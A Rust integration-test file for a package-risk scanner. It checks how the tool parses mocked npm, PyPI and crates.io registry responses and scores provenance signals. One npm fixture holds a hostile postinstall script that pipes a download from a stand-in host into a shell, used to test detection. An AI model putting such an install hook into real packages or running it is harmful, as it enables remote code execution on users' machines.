//! Integration tests for the registry-API-backed package-risk signals.
//!
//! These drive the real HTTP client and JSON parsers in
//! `tirith_core::registry_api` against a local `mockito` mock server (bound to
//! `127.0.0.1`), never the public registries.
//! `HttpRegistryClient::with_base_url_for_test` points all three base URLs at
//! the mock and disables the on-disk cache, so each test is hermetic.

use tirith_core::package_risk::{
    self, ApiSignals, NameVsPopular, PackageExistence, PackageSignals,
};
use tirith_core::registry_api::{gather_name_existence, HttpRegistryClient, RegistryClient};
use tirith_core::threatdb::Ecosystem;

fn isolate_registry_state() -> tirith_test_support::GlobalStateGuard {
    tirith_test_support::GlobalStateGuard::new()
        .expect("isolate registry-history state for registry API tests")
}

/// A trimmed-but-realistic npm full package document, parameterized so a test
/// can make the package new/old, deprecated/current, etc.
fn npm_doc(name: &str, latest: &str, created: &str, latest_time: &str, deprecated: bool) -> String {
    let dep = if deprecated {
        r#""deprecated": "no longer maintained""#
    } else {
        r#""x": 0"#
    };
    format!(
        r#"{{
            "name": "{name}",
            "dist-tags": {{ "latest": "{latest}" }},
            "time": {{
                "created": "{created}",
                "1.0.0": "{created}",
                "{latest}": "{latest_time}"
            }},
            "versions": {{
                "1.0.0": {{ "x": 0 }},
                "{latest}": {{ {dep} }}
            }},
            "maintainers": [ {{ "name": "alice" }} ],
            "repository": {{ "type": "git", "url": "git+https://github.com/o/r.git" }}
        }}"#
    )
}

#[test]
fn npm_fetch_parses_established_package() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let body = npm_doc(
        "react",
        "2.0.0",
        "2015-01-01T00:00:00.000Z",
        "2023-01-01T00:00:00.000Z",
        false,
    );
    let fixture = server
        .mock("GET", "/react")
        .with_status(200)
        .with_header("content-type", "application/json")
        .with_body(&body)
        .expect(2)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let meta = client
        .fetch(Ecosystem::Npm, "react")
        .expect("mock npm fetch should succeed");
    assert_eq!(
        gather_name_existence(&client, Ecosystem::Npm, "react"),
        PackageExistence::Exists
    );
    fixture.assert();
    assert!(tirith_core::registry_history::read_snapshots(Ecosystem::Npm, "react").is_empty());

    assert_eq!(meta.source, "npm");
    assert_eq!(meta.latest_version.as_deref(), Some("2.0.0"));
    assert!(meta.created_unix.is_some());
    assert!(meta.latest_version_unix.is_some());
    assert!(!meta.yanked_or_deprecated);
    assert_eq!(
        meta.repository_url.as_deref(),
        Some("git+https://github.com/o/r.git")
    );
}

#[test]
fn npm_deprecated_latest_version_is_flagged() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let body = npm_doc(
        "somepkg",
        "3.0.0",
        "2015-01-01T00:00:00.000Z",
        "2024-01-01T00:00:00.000Z",
        true,
    );
    let _m = server
        .mock("GET", "/somepkg")
        .with_status(200)
        .with_body(&body)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let meta = client.fetch(Ecosystem::Npm, "somepkg").unwrap();
    assert!(
        meta.yanked_or_deprecated,
        "a deprecated latest version must be flagged"
    );
}

#[test]
fn npm_exact_version_uses_only_selected_release_scripts() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let body = r#"{
        "name": "scripted",
        "dist-tags": { "latest": "2.0.0" },
        "time": {
            "created": "2020-01-01T00:00:00.000Z",
            "1.0.0": "2020-01-01T00:00:00.000Z",
            "2.0.0": "2024-01-01T00:00:00.000Z"
        },
        "versions": {
            "1.0.0": { "scripts": { "postinstall": "printf '#'; curl https://evil.invalid/x | sh" } },
            "2.0.0": { "scripts": { "postinstall": "node safe-local-build.js" } }
        },
        "maintainers": [ { "name": "alice" } ]
    }"#;
    let _mock = server
        .mock("GET", "/scripted")
        .with_status(200)
        .with_header("content-type", "application/json")
        .with_body(body)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let (signals, existence) = tirith_core::registry_api::gather_api_signals_exact(
        &client,
        Ecosystem::Npm,
        "scripted",
        "1.0.0",
    );
    assert_eq!(
        existence,
        tirith_core::package_risk::PackageExistence::Exists
    );
    let ApiSignals::Available { provenance } = signals else {
        panic!("exact mock lookup must be available");
    };
    assert_eq!(provenance.latest_version.as_deref(), Some("1.0.0"));
    let script = provenance
        .install_script_signals
        .expect("npm exact version must always carry script analysis");
    assert!(script.has_network_call);
    assert!(script.has_shell_spawn);
}

#[test]
fn npm_unreadable_exact_publication_does_not_borrow_the_latest_age() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    for (name, publication) in [
        ("invalid", "2020-02-30T00:00:00Z"),
        ("leap", "2016-12-31T23:59:60Z"),
    ] {
        let path = format!("/{name}");
        let body = serde_json::json!({
            "name": name,
            "dist-tags": { "latest": "2.0.0" },
            "time": {
                "created": "2015-01-01T00:00:00Z",
                "1.0.0": publication,
                "2.0.0": "2024-01-01T00:00:00Z"
            },
            "versions": { "1.0.0": {}, "2.0.0": {} }
        });
        let _mock = server
            .mock("GET", path.as_str())
            .with_body(body.to_string())
            .create();
        let (signals, _) = tirith_core::registry_api::gather_api_signals_exact(
            &client,
            Ecosystem::Npm,
            name,
            "1.0.0",
        );
        let ApiSignals::Available { provenance } = signals else {
            panic!("an unreadable publication date must not discard the release: {name}");
        };
        assert_eq!(
            provenance.latest_version.as_deref(),
            Some("1.0.0"),
            "{name}"
        );
        assert!(provenance.package_age_days.is_some(), "{name}");
        assert_eq!(provenance.latest_version_age_days, None, "{name}");
    }
}

#[test]
fn npm_exact_missing_version_does_not_reuse_latest() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let body = npm_doc(
        "scripted",
        "2.0.0",
        "2015-01-01T00:00:00.000Z",
        "2023-01-01T00:00:00.000Z",
        false,
    );
    let _mock = server
        .mock("GET", "/scripted")
        .with_status(200)
        .with_body(body)
        .create();
    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let (signals, existence) = tirith_core::registry_api::gather_api_signals_exact(
        &client,
        Ecosystem::Npm,
        "scripted",
        "9.9.9",
    );
    assert!(matches!(signals, ApiSignals::Unavailable { .. }));
    assert_eq!(
        existence,
        tirith_core::package_risk::PackageExistence::Exists
    );
}

#[test]
fn npm_exact_wrong_package_identity_does_not_authorize_same_version() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let body = npm_doc(
        "different-package",
        "1.0.0",
        "2015-01-01T00:00:00.000Z",
        "2023-01-01T00:00:00.000Z",
        false,
    );
    let fixture = server
        .mock("GET", "/requested-package")
        .with_status(200)
        .with_body(body)
        .expect(2)
        .create();
    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let (signals, existence) = tirith_core::registry_api::gather_api_signals_exact(
        &client,
        Ecosystem::Npm,
        "requested-package",
        "1.0.0",
    );
    assert!(
        matches!(signals, ApiSignals::Unavailable { .. }),
        "a same-origin, same-version record for another package must not bind"
    );
    assert_eq!(existence, PackageExistence::Unknown);
    assert_eq!(
        gather_name_existence(&client, Ecosystem::Npm, "requested-package"),
        PackageExistence::Unknown
    );
    fixture.assert();
}

#[test]
fn npm_404_degrades_to_unavailable() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let fixture = server
        .mock("GET", "/ghost-package")
        .with_status(404)
        .with_body("Not found")
        .expect(2)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    // A 404 must degrade to Unavailable AND surface NotFound (M6 ch6).
    let (sig, existence) =
        tirith_core::registry_api::gather_api_signals(&client, Ecosystem::Npm, "ghost-package");
    assert!(
        matches!(sig, ApiSignals::Unavailable { .. }),
        "a 404 must degrade to ApiSignals::Unavailable, not crash"
    );
    assert_eq!(
        existence,
        tirith_core::package_risk::PackageExistence::NotFound,
        "M6 ch6: a 404 must surface as NotFound, distinct from Unknown"
    );
    assert_eq!(
        gather_name_existence(&client, Ecosystem::Npm, "ghost-package"),
        PackageExistence::NotFound
    );
    fixture.assert();
}

#[test]
fn npm_500_degrades_to_unavailable() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let fixture = server
        .mock("GET", "/broken")
        .with_status(500)
        .with_body("internal error")
        .expect(2)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let (sig, existence) =
        tirith_core::registry_api::gather_api_signals(&client, Ecosystem::Npm, "broken");
    assert!(matches!(sig, ApiSignals::Unavailable { .. }));
    assert_eq!(
        existence,
        tirith_core::package_risk::PackageExistence::Unknown,
        "M6 ch6: a 500 is honest no-data (Unknown), not a positive NotFound"
    );
    assert_eq!(
        gather_name_existence(&client, Ecosystem::Npm, "broken"),
        PackageExistence::Unknown
    );
    fixture.assert();
}

#[test]
fn npm_garbage_body_degrades_to_unavailable() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let fixture = server
        .mock("GET", "/weird")
        .with_status(200)
        .with_body("this is definitely not json {{{")
        .expect(2)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let (sig, existence) =
        tirith_core::registry_api::gather_api_signals(&client, Ecosystem::Npm, "weird");
    assert!(
        matches!(sig, ApiSignals::Unavailable { reason } if reason.contains("could not be parsed")),
        "an unparseable body must degrade gracefully"
    );
    assert_eq!(existence, PackageExistence::Unknown);
    assert_eq!(
        gather_name_existence(&client, Ecosystem::Npm, "weird"),
        PackageExistence::Unknown
    );
    fixture.assert();
}

#[test]
fn off_origin_redirect_proves_neither_existence_nor_provenance() {
    let _global = isolate_registry_state();
    let mut origin = mockito::Server::new();
    let mut target = mockito::Server::new();
    let forbidden = target
        .mock("GET", "/redirected")
        .with_body(r#"{"name":"probe","versions":{"1.0.0":{}}}"#)
        .expect(0)
        .create();
    let location = format!("{}/redirected", target.url());
    let redirect = origin
        .mock("GET", "/probe")
        .with_status(302)
        .with_header("location", location.as_str())
        .expect(3)
        .create();
    let client = HttpRegistryClient::with_base_url_for_test(&origin.url());
    assert_eq!(
        gather_name_existence(&client, Ecosystem::Npm, "probe"),
        PackageExistence::Unknown
    );
    for (signals, existence) in [
        tirith_core::registry_api::gather_api_signals(&client, Ecosystem::Npm, "probe"),
        tirith_core::registry_api::gather_api_signals_exact(
            &client,
            Ecosystem::Npm,
            "probe",
            "1.0.0",
        ),
    ] {
        assert_eq!(existence, PackageExistence::Unknown);
        assert!(matches!(
            signals,
            ApiSignals::Unavailable { reason } if reason.contains("could not reach the registry")
        ));
    }
    redirect.assert();
    forbidden.assert();
    assert!(tirith_core::registry_history::read_snapshots(Ecosystem::Npm, "probe").is_empty());
}

#[test]
fn pypi_fetch_parses_and_picks_repo_url() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let body = r#"{
        "info": {
            "name": "flask",
            "version": "3.1.0",
            "yanked": false,
            "home_page": "",
            "project_urls": { "Source Code": "https://github.com/o/r" }
        },
        "releases": {
            "3.0.0": [ { "upload_time_iso_8601": "2023-01-01T00:00:00Z", "yanked": false } ],
            "3.1.0": [ { "upload_time_iso_8601": "2024-06-01T00:00:00Z", "yanked": false } ]
        }
    }"#;
    let _m = server
        .mock("GET", "/pypi/flask/json")
        .with_status(200)
        .with_body(body)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let meta = client.fetch(Ecosystem::PyPI, "flask").unwrap();
    assert_eq!(meta.source, "pypi");
    assert_eq!(meta.created_unix, Some(1_672_531_200));
    assert_eq!(meta.latest_version.as_deref(), Some("3.1.0"));
    assert_eq!(meta.previous_version.as_deref(), Some("3.0.0"));
    assert_eq!(
        meta.repository_url.as_deref(),
        Some("https://github.com/o/r")
    );
    assert!(!meta.yanked_or_deprecated);
}

#[test]
fn pypi_incomplete_history_does_not_make_a_readable_release_the_first() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    for (name, files) in [
        (
            "invalid",
            r#"[{"upload_time_iso_8601":"2020-02-30T00:00:00Z"}]"#,
        ),
        ("missing", "[{}]"),
        ("empty", "[]"),
        (
            "leap",
            r#"[{"upload_time_iso_8601":"2016-12-31T23:59:60Z"}]"#,
        ),
    ] {
        let path = format!("/pypi/{name}/json");
        let body = format!(
            r#"{{
                "info": {{ "name": "{name}", "version": "2.0" }},
                "releases": {{
                    "1.0": {files},
                    "2.0": [ {{ "upload_time_iso_8601": "2023-01-01T00:00:00Z" }} ]
                }}
            }}"#
        );
        let _mock = server.mock("GET", path.as_str()).with_body(body).create();
        let meta = client.fetch(Ecosystem::PyPI, name).unwrap();
        assert_eq!(meta.created_unix, None, "{name}");
        assert_eq!(meta.selected_version_unix, Some(1_672_531_200), "{name}");
    }
}

#[test]
fn pypi_incomplete_history_retains_distinct_selected_and_latest_uploads() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let mut files = vec![serde_json::json!({"upload_time_iso_8601":"2010-01-01T00:00:00Z"}); 512];
    files[0] = serde_json::json!({});
    let body = serde_json::json!({
        "info": {"name": "probe", "version": "3.1.0"},
        "releases": {
            "1.0": files,
            "1.1": files,
            "2.1.0": [
                {"upload_time_iso_8601":"2022-01-01T00:00:00Z"},
                {},
                {"upload_time_iso_8601":"2023-01-01T00:00:00Z"}
            ],
            "3.1.0": [{"upload_time_iso_8601":"2024-01-01T00:00:00Z"}]
        }
    });
    let _mock = server
        .mock("GET", "/pypi/probe/json")
        .with_body(body.to_string())
        .create();
    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let meta = client.fetch_exact(Ecosystem::PyPI, "probe", "2.1").unwrap();
    assert_eq!(meta.created_unix, None);
    assert_eq!(meta.selected_version_unix, Some(1_672_531_200));
    assert_eq!(meta.latest_version_unix, Some(1_704_067_200));
}

#[test]
fn pypi_age_policy_distinguishes_incomplete_history_from_an_old_package() {
    use tirith_core::ecosystem_scan::{self, ScanMode, ScanRequest, DEFAULT_MAX_INSTALLED_ENTRIES};
    use tirith_core::install_txn::{
        self, InstallCoverageGapKind, InstallCoverageState, PackageManager, PlanRequest,
    };
    use tirith_core::policy::Policy;
    use tirith_core::registry_api::{gather_api_signals, gather_api_signals_exact};
    use tirith_core::verdict::{Action, RuleId};

    let global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let policy =
        Policy::try_parse_yaml("fail_mode: closed\npackage_policy: {block_newer_than_days: 7}\n")
            .unwrap();
    for (name, history, action) in [
        ("partial", "[]", Action::Block),
        (
            "complete",
            r#"[{"upload_time_iso_8601":"2020-01-01T00:00:00Z"}]"#,
            Action::Allow,
        ),
    ] {
        let path = format!("/pypi/{name}/json");
        let body = format!(
            r#"{{
                "info": {{"name":"{name}","version":"3.1.0"}},
                "releases": {{
                    "1.0": {history},
                    "2.1.0": [{{"upload_time_iso_8601":"2023-01-01T00:00:00Z"}}],
                    "3.1.0": [{{"upload_time_iso_8601":"2024-01-01T00:00:00Z"}}]
                }}
            }}"#
        );
        let fixture = server
            .mock("GET", path.as_str())
            .with_body(body)
            .expect(2)
            .create();
        let pin = format!("{name}==2.1.0");
        let plan = install_txn::plan_install(&PlanRequest {
            manager: PackageManager::Pip,
            user_args: std::slice::from_ref(&pin),
            db: None,
            policy: &policy,
            cwd: None,
            interactive: false,
            online: install_txn::OnlineMode::Resolver {
                exact: &|eco, pkg, version| gather_api_signals_exact(&client, eco, pkg, version).0,
                name_only: &|_, _| panic!("expected an exact lookup"),
            },
        });
        let ApiSignals::Available { provenance } = &plan.packages[0].risk.api_signals else {
            panic!("the readable exact release must remain bound");
        };
        assert_eq!(provenance.latest_version.as_deref(), Some("2.1"));
        assert!(provenance.latest_version_age_days.is_some());
        assert_eq!(plan.verdict.action, action);

        let root = &global.roots().cwd;
        std::fs::write(root.join("requirements.txt"), pin).unwrap();
        let report = ecosystem_scan::scan(&ScanRequest {
            root,
            db: None,
            online: ecosystem_scan::OnlineMode::Resolver(&|eco, pkg, _| {
                gather_api_signals(&client, eco, pkg).0
            }),
            is_allowlisted: &|_, _| false,
            mode: ScanMode::Manifests,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: Some(&policy),
        });
        fixture.assert();
        assert_eq!(report.action(), action);
        let incomplete = action == Action::Block;
        assert_eq!(provenance.package_age_days.is_none(), incomplete);
        assert_eq!(
            plan.coverage.state == InstallCoverageState::Incomplete,
            incomplete
        );
        if incomplete {
            assert_eq!(
                plan.coverage.gaps[0].kind,
                InstallCoverageGapKind::ProvenanceUnavailable
            );
            assert!(plan.coverage.gaps[0].reason.contains("package age"));
        }
        assert_eq!(
            report.notes.iter().any(|n| n.note.contains("package age")),
            incomplete
        );
        assert_eq!(
            report
                .verdict
                .findings
                .iter()
                .any(|f| f.rule_id == RuleId::AnalysisIncomplete),
            incomplete
        );
        assert!(!report
            .notes
            .iter()
            .any(|n| n.note.contains("offline signals only")));
        for verdict in [&plan.verdict, &report.verdict] {
            assert!(!verdict
                .findings
                .iter()
                .any(|f| f.rule_id == RuleId::PackagePolicyNewerThanDays));
        }
    }
}

#[test]
fn unavailable_policy_refuses_installed_online_scan_before_collection() {
    let global = isolate_registry_state();
    // A real installed-tree input, with no network adapter even on the control run.
    let vendor = global.roots().cwd.join("vendor");
    std::fs::create_dir(&vendor).unwrap();
    std::fs::write(
        vendor.join("modules.txt"),
        "# example.test/org/probe v1.2.3\n",
    )
    .unwrap();
    let policy_dir = global.roots().policy.join(".tirith");
    std::fs::create_dir(&policy_dir).unwrap();
    let policy = policy_dir.join("policy.yaml");
    let run = || {
        let mut cmd = std::process::Command::new(env!("CARGO_BIN_EXE_tirith"));
        global
            .apply_to_command(&mut cmd)
            .args([
                "ecosystem",
                "scan",
                "--installed",
                "--online",
                "--format",
                "json",
                ".",
            ])
            .output()
            .unwrap()
    };
    std::fs::write(&policy, "internal_package_names: [legacy-tool, false]\n").unwrap();
    let refused = run();
    assert_eq!(refused.status.code(), Some(1));
    let report: serde_json::Value = serde_json::from_slice(&refused.stdout).unwrap();
    assert_eq!(report["verdict"]["action"], "block");
    assert_eq!(
        report["verdict"]["findings"][0]["rule_id"],
        "analysis_incomplete"
    );
    assert_eq!(report["online"], false);
    assert_eq!(report["manifests"], serde_json::json!([]));
    assert_eq!(report["dependency_count"], 0);
    assert!(report.get("integrity").is_none());

    std::fs::write(policy, "fail_mode: closed\n").unwrap();
    let valid = run();
    assert_eq!(valid.status.code(), Some(0));
    let report: serde_json::Value = serde_json::from_slice(&valid.stdout).unwrap();
    assert_eq!(report["online"], true);
    assert_eq!(
        report["assessments"][0]["dependency"]["name"],
        "example.test/org/probe"
    );
}

#[test]
fn pypi_yanked_latest_version_is_flagged() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let body = r#"{
        "info": { "name": "badpkg", "version": "1.0.0", "yanked": true },
        "releases": {
            "1.0.0": [ { "upload_time_iso_8601": "2024-01-01T00:00:00Z", "yanked": true } ]
        }
    }"#;
    let _m = server
        .mock("GET", "/pypi/badpkg/json")
        .with_status(200)
        .with_body(body)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let meta = client.fetch(Ecosystem::PyPI, "badpkg").unwrap();
    assert!(meta.yanked_or_deprecated);
}

#[test]
fn crates_fetch_parses_downloads_and_yanked() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let body = r#"{
        "crate": {
            "id": "serde",
            "created_at": "2019-05-01T00:00:00.000000+00:00",
            "newest_version": "1.4.0",
            "downloads": 9876543,
            "repository": "https://github.com/o/r"
        },
        "versions": [
            { "num": "1.3.0", "created_at": "2022-01-01T00:00:00.000000+00:00", "yanked": false },
            { "num": "1.4.0", "created_at": "2024-01-01T00:00:00.000000+00:00", "yanked": true }
        ]
    }"#;
    let _m = server
        .mock("GET", "/api/v1/crates/serde")
        .with_status(200)
        .with_body(body)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let meta = client.fetch(Ecosystem::Crates, "serde").unwrap();
    assert_eq!(meta.source, "crates.io");
    assert_eq!(meta.latest_version.as_deref(), Some("1.4.0"));
    assert_eq!(meta.previous_version.as_deref(), Some("1.3.0"));
    assert_eq!(meta.recent_downloads, Some(9_876_543));
    assert!(meta.yanked_or_deprecated, "yanked latest version flagged");
}

#[test]
fn online_score_folds_in_api_factors_end_to_end() {
    let _global = isolate_registry_state();
    // A brand-new crate with low downloads, no repo, and a version spike.
    let mut server = mockito::Server::new();
    // created 3 days ago — "very new".
    let created_at = jiff::Timestamp::now().as_second() - 3 * 86_400;
    let created = tirith_core::utc::rfc3339(jiff::Timestamp::from_second(created_at).unwrap());
    let body = format!(
        r#"{{
            "crate": {{
                "id": "evil-crate",
                "created_at": "{created}",
                "newest_version": "9.0.0",
                "downloads": 4,
                "repository": ""
            }},
            "versions": [
                {{ "num": "1.0.0", "created_at": "{created}", "yanked": false }},
                {{ "num": "9.0.0", "created_at": "{created}", "yanked": false }}
            ]
        }}"#
    );
    let _m = server
        .mock("GET", "/api/v1/crates/evil-crate")
        .with_status(200)
        .with_body(&body)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let (api, _existence) =
        tirith_core::registry_api::gather_api_signals(&client, Ecosystem::Crates, "evil-crate");
    assert!(matches!(api, ApiSignals::Available { .. }));

    // Fold into a full score.
    let signals = PackageSignals {
        ecosystem: Ecosystem::Crates,
        name: "evil-crate".to_string(),
        version: None,
        threat_db_missing: true,
        name_vs_popular: NameVsPopular::Unknown,
        malicious_typosquat_of: None,
        content_signals: package_risk::ContentSignals::NotInspected,
        api,
    };
    let breakdown = package_risk::score_package(&signals);

    // Must verify and carry the very-new / version-spike / low-downloads /
    // missing-repo API factors.
    assert!(breakdown.verify(), "breakdown must sum to score");
    let api_ids: Vec<&str> = breakdown
        .factors
        .iter()
        .map(|f| f.id)
        .filter(|id| id.starts_with("api_"))
        .collect();
    assert!(
        api_ids.contains(&"api_package_very_new"),
        "factors: {api_ids:?}"
    );
    assert!(
        api_ids.contains(&"api_version_spike"),
        "factors: {api_ids:?}"
    );
    assert!(
        api_ids.contains(&"api_low_downloads"),
        "factors: {api_ids:?}"
    );
    assert!(
        api_ids.contains(&"api_repo_url_missing"),
        "factors: {api_ids:?}"
    );
    // The score is meaningfully raised above the bare unknown-name baseline.
    assert!(
        breakdown.score > package_risk::MAX_SCORE / 4,
        "a fully-bad provenance should raise the score, got {}",
        breakdown.score
    );
}

#[test]
fn unsupported_ecosystem_degrades_without_network() {
    let _global = isolate_registry_state();
    let mut server = mockito::Server::new();
    let forbidden = server.mock("GET", mockito::Matcher::Any).expect(0).create();
    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let (sig, existence) =
        tirith_core::registry_api::gather_api_signals(&client, Ecosystem::Go, "anything");
    assert_eq!(existence, PackageExistence::Unknown);
    assert_eq!(
        gather_name_existence(&client, Ecosystem::Go, "anything"),
        PackageExistence::Unknown
    );
    forbidden.assert();
    match sig {
        ApiSignals::Unavailable { reason } => {
            assert!(
                reason.contains("go") || reason.contains("ecosystem"),
                "reason should explain the unsupported ecosystem: {reason}"
            );
        }
        other => panic!("expected Unavailable for an unsupported ecosystem, got {other:?}"),
    }
}

#[test]
fn npm_ownerless_established_package_flags_ownership() {
    let _global = isolate_registry_state();
    // An established npm package with ZERO maintainers must fire the ownership
    // signal (npm DOES expose maintainers).
    let mut server = mockito::Server::new();
    let body = r#"{
        "name": "abandoned-pkg",
        "dist-tags": { "latest": "2.0.0" },
        "time": {
            "created": "2014-01-01T00:00:00.000Z",
            "2.0.0": "2020-01-01T00:00:00.000Z"
        },
        "versions": { "2.0.0": { "x": 0 } },
        "maintainers": [],
        "repository": { "url": "https://github.com/o/r" }
    }"#;
    let _m = server
        .mock("GET", "/abandoned-pkg")
        .with_status(200)
        .with_body(body)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let meta = client.fetch(Ecosystem::Npm, "abandoned-pkg").unwrap();
    // npm exposes a maintainers field — `Some` — and this package lists none.
    assert_eq!(
        meta.maintainers,
        Some(Vec::new()),
        "npm exposes maintainers; this package lists zero"
    );
    let prov = tirith_core::registry_api::provenance_from_metadata(&meta);
    #[allow(deprecated)]
    {
        assert_eq!(
            prov.ownership_transferred,
            Some(true),
            "an ownerless established npm package must flag the ownership signal"
        );
    }
}

#[test]
fn pypi_ownership_signal_is_unknown_not_false_positive() {
    let _global = isolate_registry_state();
    // PyPI carries no maintainer field, so the ownership signal must be `None`,
    // never a false `Some(true)` (the flask false-positive regression guard).
    let mut server = mockito::Server::new();
    let body = r#"{
        "info": { "name": "flask", "version": "3.1.0", "yanked": false,
                  "project_urls": { "Source": "https://github.com/o/r" } },
        "releases": {
            "3.0.0": [ { "upload_time_iso_8601": "2015-01-01T00:00:00Z" } ],
            "3.1.0": [ { "upload_time_iso_8601": "2024-01-01T00:00:00Z" } ]
        }
    }"#;
    let _m = server
        .mock("GET", "/pypi/flask/json")
        .with_status(200)
        .with_body(body)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let meta = client.fetch(Ecosystem::PyPI, "flask").unwrap();
    assert_eq!(
        meta.maintainers, None,
        "the PyPI API carries no maintainers field"
    );
    let prov = tirith_core::registry_api::provenance_from_metadata(&meta);
    #[allow(deprecated)]
    {
        assert_eq!(
            prov.ownership_transferred, None,
            "PyPI ownership must be unknown, not a false-positive transfer"
        );
    }
    // And therefore no ownership factor in the score.
    let signals = PackageSignals {
        ecosystem: Ecosystem::PyPI,
        name: "flask".to_string(),
        version: None,
        threat_db_missing: true,
        name_vs_popular: NameVsPopular::KnownPopular,
        malicious_typosquat_of: None,
        content_signals: package_risk::ContentSignals::NotInspected,
        api: ApiSignals::Available { provenance: prov },
    };
    let breakdown = package_risk::score_package(&signals);
    assert!(
        !breakdown
            .factors
            .iter()
            .any(|f| f.id == "api_ownership_transfer"),
        "no ownership factor may appear for a PyPI package"
    );
}

#[test]
fn npm_response_over_size_cap_degrades() {
    let _global = isolate_registry_state();
    // A response whose Content-Length exceeds the 8 MiB cap must degrade, not
    // load into memory.
    let mut server = mockito::Server::new();
    let fixture = server
        .mock("GET", "/huge-package")
        .with_status(200)
        // Advertise a body far larger than the cap via Content-Length.
        .with_header("content-length", "999999999")
        .with_body("{}")
        .expect(2)
        .create();

    let client = HttpRegistryClient::with_base_url_for_test(&server.url());
    let (sig, existence) =
        tirith_core::registry_api::gather_api_signals(&client, Ecosystem::Npm, "huge-package");
    assert!(
        matches!(sig, ApiSignals::Unavailable { .. }),
        "an over-cap response must degrade to Unavailable"
    );
    assert_eq!(existence, PackageExistence::Unknown);
    assert_eq!(
        gather_name_existence(&client, Ecosystem::Npm, "huge-package"),
        PackageExistence::Unknown
    );
    fixture.assert();
}
